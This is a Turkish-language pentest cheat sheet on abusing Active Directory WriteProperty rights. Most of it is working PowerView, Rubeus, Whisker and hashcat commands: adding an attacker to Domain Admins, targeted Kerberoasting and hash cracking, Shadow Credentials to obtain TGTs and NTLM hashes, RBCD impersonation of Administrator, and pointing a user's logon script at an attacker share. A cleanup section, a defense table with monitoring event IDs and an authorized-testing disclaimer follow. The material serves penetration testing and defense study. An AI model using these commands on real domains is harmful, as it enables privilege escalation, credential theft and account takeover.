# 🔐 Active Directory — WriteProperty ACL Cheat Sheet

> **WriteProperty** yetkisi — bir kullanıcıya AD nesnesinin **belirli veya tüm özniteliklerine yazma** izni verir.  
> GenericWrite'tan farkı: **daha ayrıntılı (granüler)** olabilir — bazen yalnızca tek bir özniteliğe (ör. `member`) yazma yetkisi verilir.

---

## 📌 Keşif (Enumeration)

### Tüm WriteProperty Yetkilerini Bulma
```powershell
Get-DomainObjectAcl | Where-Object {$_.ActiveDirectoryRights -match "WriteProperty"} |
  Select-Object @{Name="PrincipalName"; Expression={Convert-SidToName $_.SecurityIdentifier}},
                @{Name="ObjectSid";     Expression={Convert-SidToName $_.ObjectSid}},
                ActiveDirectoryRights,
                ObjectAceType -Unique
```

### Belirli Bir Nesnede WriteProperty Arama
```powershell
Get-DomainObjectAcl -Identity "jkimmich" |
  Where-Object {$_.ActiveDirectoryRights -match "WriteProperty"} |
  Select-Object @{Name="PrincipalName"; Expression={Convert-SidToName $_.SecurityIdentifier}},
                ActiveDirectoryRights,
                ObjectAceType -Unique
```

### Belirli Bir Kullanıcının WriteProperty Yetkilerini Bulma
```powershell
$sid = Convert-NameToSid "attacker_user"
Get-DomainObjectAcl | Where-Object {
    $_.ActiveDirectoryRights -match "WriteProperty" -and
    $_.SecurityIdentifier -eq $sid
} | Select-Object ObjectDN, ObjectAceType, ActiveDirectoryRights
```

> ⚠️ **ObjectAceType** önemlidir — hangi özniteliğe yazma yetkisi olduğunu gösterir:
> - `00000000-0000-0000-0000-000000000000` → **Tüm öznitelikler** (GenericWrite ile eşdeğer)
> - `bf9679c0-...` → yalnızca `member` özniteliği
> - `f3a64788-...` → yalnızca `servicePrincipalName`
> - `5b47d60f-...` → yalnızca `msDS-KeyCredentialLink`

### BloodHound ile
```
BloodHound → attacker_user → Outbound Object Control → WriteProperty / AddMember / AddSelf
```

---

## ⚔️ İstismar — Özniteliğe Göre

---

### 📋 `member` Özniteliği → Gruba Dahil Olma

**WriteProperty + `member` ACE** varsa:
```powershell
# Kendinizi gruba ekleyin
Add-DomainGroupMember -Identity "Domain Admins" -Members "attacker_user"

# Kontrol etme
Get-DomainGroupMember -Identity "Domain Admins" | Select MemberName
```

**Net.exe ile:**
```cmd
net group "Domain Admins" attacker_user /add /domain
```

---

### 🔑 `servicePrincipalName` Özniteliği → Targeted Kerberoasting

**WriteProperty + `servicePrincipalName` ACE** varsa:
```powershell
# SPN ekle
Set-DomainObject -Identity "jkimmich" -Set @{servicePrincipalName="fake/spn.domain.local"}

# Kerberoasting yap
Get-DomainSPNTicket -Identity "jkimmich" -OutputFormat Hashcat | Out-File spn_hash.txt

# Hashcat ile kır
hashcat -m 13100 spn_hash.txt /usr/share/wordlists/rockyou.txt

# Temizlik — SPN'i sil
Set-DomainObject -Identity "jkimmich" -Clear servicePrincipalName
```

---

### 🗝️ `msDS-KeyCredentialLink` Özniteliği → Shadow Credentials

**WriteProperty + `msDS-KeyCredentialLink` ACE** varsa:
```powershell
# Whisker ile Shadow Credential ekle
Whisker.exe add /target:jkimmich

# Rubeus ile TGT al
Rubeus.exe asktgt /user:jkimmich /certificate:<base64> /password:<pass> /domain:domain.local /ptt

# TGT'den NTLM hash alma
Rubeus.exe asktgt ... /getcredentials
```
```bash
# Linux — pywhisker ile
pywhisker.py -d domain.local -u attacker_user -p Password1 --target jkimmich --action add
```

---

### 🖥️ `msDS-AllowedToActOnBehalfOfOtherIdentity` → RBCD

**WriteProperty + bu öznitelik** varsa (bilgisayar nesnelerinde):
```powershell
# Sahte bilgisayar hesabı oluştur
New-MachineAccount -MachineAccount "FakePC" `
                   -Password (ConvertTo-SecureString "P@ss123!" -AsPlainText -Force)

$fakeSID = Get-DomainComputer "FakePC" -Properties objectsid | Select -Expand objectsid

# Özniteliği yaz
$SD = New-Object Security.AccessControl.RawSecurityDescriptor `
      -ArgumentList "O:BAD:(A;;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;$fakeSID)"
$SDBytes = New-Object byte[] ($SD.BinaryLength)
$SD.GetBinaryForm($SDBytes, 0)

Set-DomainObject -Identity "TARGETPC$" `
                 -Set @{'msds-allowedtoactonbehalfofotheridentity' = $SDBytes}

# S4U2Self/S4U2Proxy ile Administrator bileti alma
Rubeus.exe s4u /user:FakePC$ /rc4:<NTLM> `
              /impersonateuser:Administrator `
              /msdsspn:cifs/TARGETPC.domain.local /ptt
```

---

### 📂 `scriptPath` / `profilePath` Özniteliği → Oturum Açma Betiği (Logon Script)

```powershell
# Oturum açma betiğini değiştir
Set-DomainObject -Identity "jkimmich" -Set @{scriptpath="\\attacker_share\evil.ps1"}

# Profil yolunu değiştir
Set-DomainObject -Identity "jkimmich" -Set @{profilepath="\\attacker_share\profile"}
```

---

### 🕒 `adminCount` Özniteliği → SDProp Atlama (Bypass)

```powershell
# adminCount = 0 yaparak AdminSDHolder korumasını devre dışı bırak
Set-DomainObject -Identity "jkimmich" -Set @{adminCount=0}
# Sonrasında ACL'leri değiştirmek mümkün olur
```

---

### 📧 `altSecurityIdentities` → Sertifika Eşleme (Mapping)

```powershell
# Kendi sertifikanızı hedef hesapla ilişkilendirin
Set-DomainObject -Identity "jkimmich" `
                 -Set @{altSecurityIdentities="X509:<I>CN=CA<S>CN=attacker_cert"}
# Ardından sertifika ile o hesap gibi kimlik doğrulama yapılabilir
```

---

## 🔄 Tam Saldırı Zinciri (Attack Chain)

```
WriteProperty yetkisi
    │
    ├──► member                       → Gruba eklen → Yetki Yükseltme (Privilege Escalation)
    │
    ├──► servicePrincipalName         → SPN ekle → Kerberoast → Parolayı kır
    │
    ├──► msDS-KeyCredentialLink       → Shadow Credentials → TGT → NTLM hash
    │
    ├──► msDS-AllowedToActOnBehalf... → RBCD → S4U2Proxy → Impersonation
    │
    ├──► scriptPath / profilePath     → Logon Script → Kod Çalıştırma
    │
    └──► altSecurityIdentities        → Sertifika eşleme → Hesabı ele geçir
```

---

## 🧹 Temizlik (Cleanup)

```powershell
# Gruptan çıkma
Remove-DomainGroupMember -Identity "Domain Admins" -Members "attacker_user"

# SPN silme
Set-DomainObject -Identity "jkimmich" -Clear servicePrincipalName

# Shadow Credential silme
Whisker.exe remove /target:jkimmich /deviceid:<GUID>

# RBCD silme
Set-DomainObject -Identity "TARGETPC$" -Clear msds-allowedtoactonbehalfofotheridentity

# Oturum açma betiğini silme
Set-DomainObject -Identity "jkimmich" -Clear scriptpath
```

---

## 🛡️ Savunma (Defense)

| Kontrol | Açıklama |
|--------|----------|
| **Ayrıntılı (Granüler) ACL denetimi** | `ObjectAceType` ile hangi özniteliğin değiştirildiğini takip etmek |
| **msDS-KeyCredentialLink izleme** | Shadow Credentials saldırılarını tespit etmek |
| **SPN değişikliklerini izleme** | Targeted Kerberoasting saldırılarını tespit etmek |
| **MachineAccountQuota = 0** | Sahte makine hesabı oluşturulmasını engellemek |
| **Protected Users Grubu** | Delegasyon saldırılarından korunmak |
| **AdminSDHolder** | Yetkili hesapların ACL'lerini korumak |
| **Tiered Admin Modeli** | WriteProperty yetkisinin yayılmasını sınırlandırmak |

### İzleme İçin Event ID'ler
```
5136 → AD özniteliğinin değiştirilmesi (member, SPN, KeyCredential, RBCD)
4769 → Kerberos servis bileti talebi (Kerberoasting)
4741 → Yeni bilgisayar hesabı (sahte makine hesabı)
4662 → AD nesnesine erişim
```

---

## 🔧 Kullanılan Araçlar

| Araç | İşlev |
|------|----------|
| `PowerView` | Keşif, öznitelik yazma |
| `BloodHound` | Saldırı yolu görselleştirme |
| `Whisker / pywhisker` | Shadow Credentials |
| `Rubeus` | Kerberoasting, TGT, S4U |
| `Impacket` | Linux üzerinden RBCD, S4U |
| `StandIn` | SPN, RBCD manipülasyonu |

---

## ⚖️ WriteProperty vs GenericWrite vs WriteOwner — Karşılaştırma

| Özellik | WriteProperty | GenericWrite | WriteOwner |
|-----------|--------------|-------------|------------|
| Ayrıntı düzeyi (Granülerlik) | ✅ Özniteliğe göre | ❌ Tümü | ❌ Yalnızca sahiplik |
| Sahibi değiştirme | ❌ | ❌ | ✅ |
| Tüm öznitelikleri değiştirme | Koşula bağlı | ✅ | ❌ (WriteDACL sonrası) |
| Doğrudan istismar | ✅ (özniteliğe göre) | ✅ | Zincir gerekir |
| Shadow Credentials | ✅ (KeyCredLink) | ✅ | ✅ (zincir) |
| RBCD | ✅ (AllowedToAct) | ✅ | ✅ (zincir) |
| Kerberoasting | ✅ (SPN) | ✅ | ✅ (zincir) |
| Gruba dahil olma | ✅ (member) | ✅ | ✅ (zincir) |

---

*Bu cheat sheet yalnızca yetkili sızma testi ortamlarında kullanılmak üzere hazırlanmıştır.*
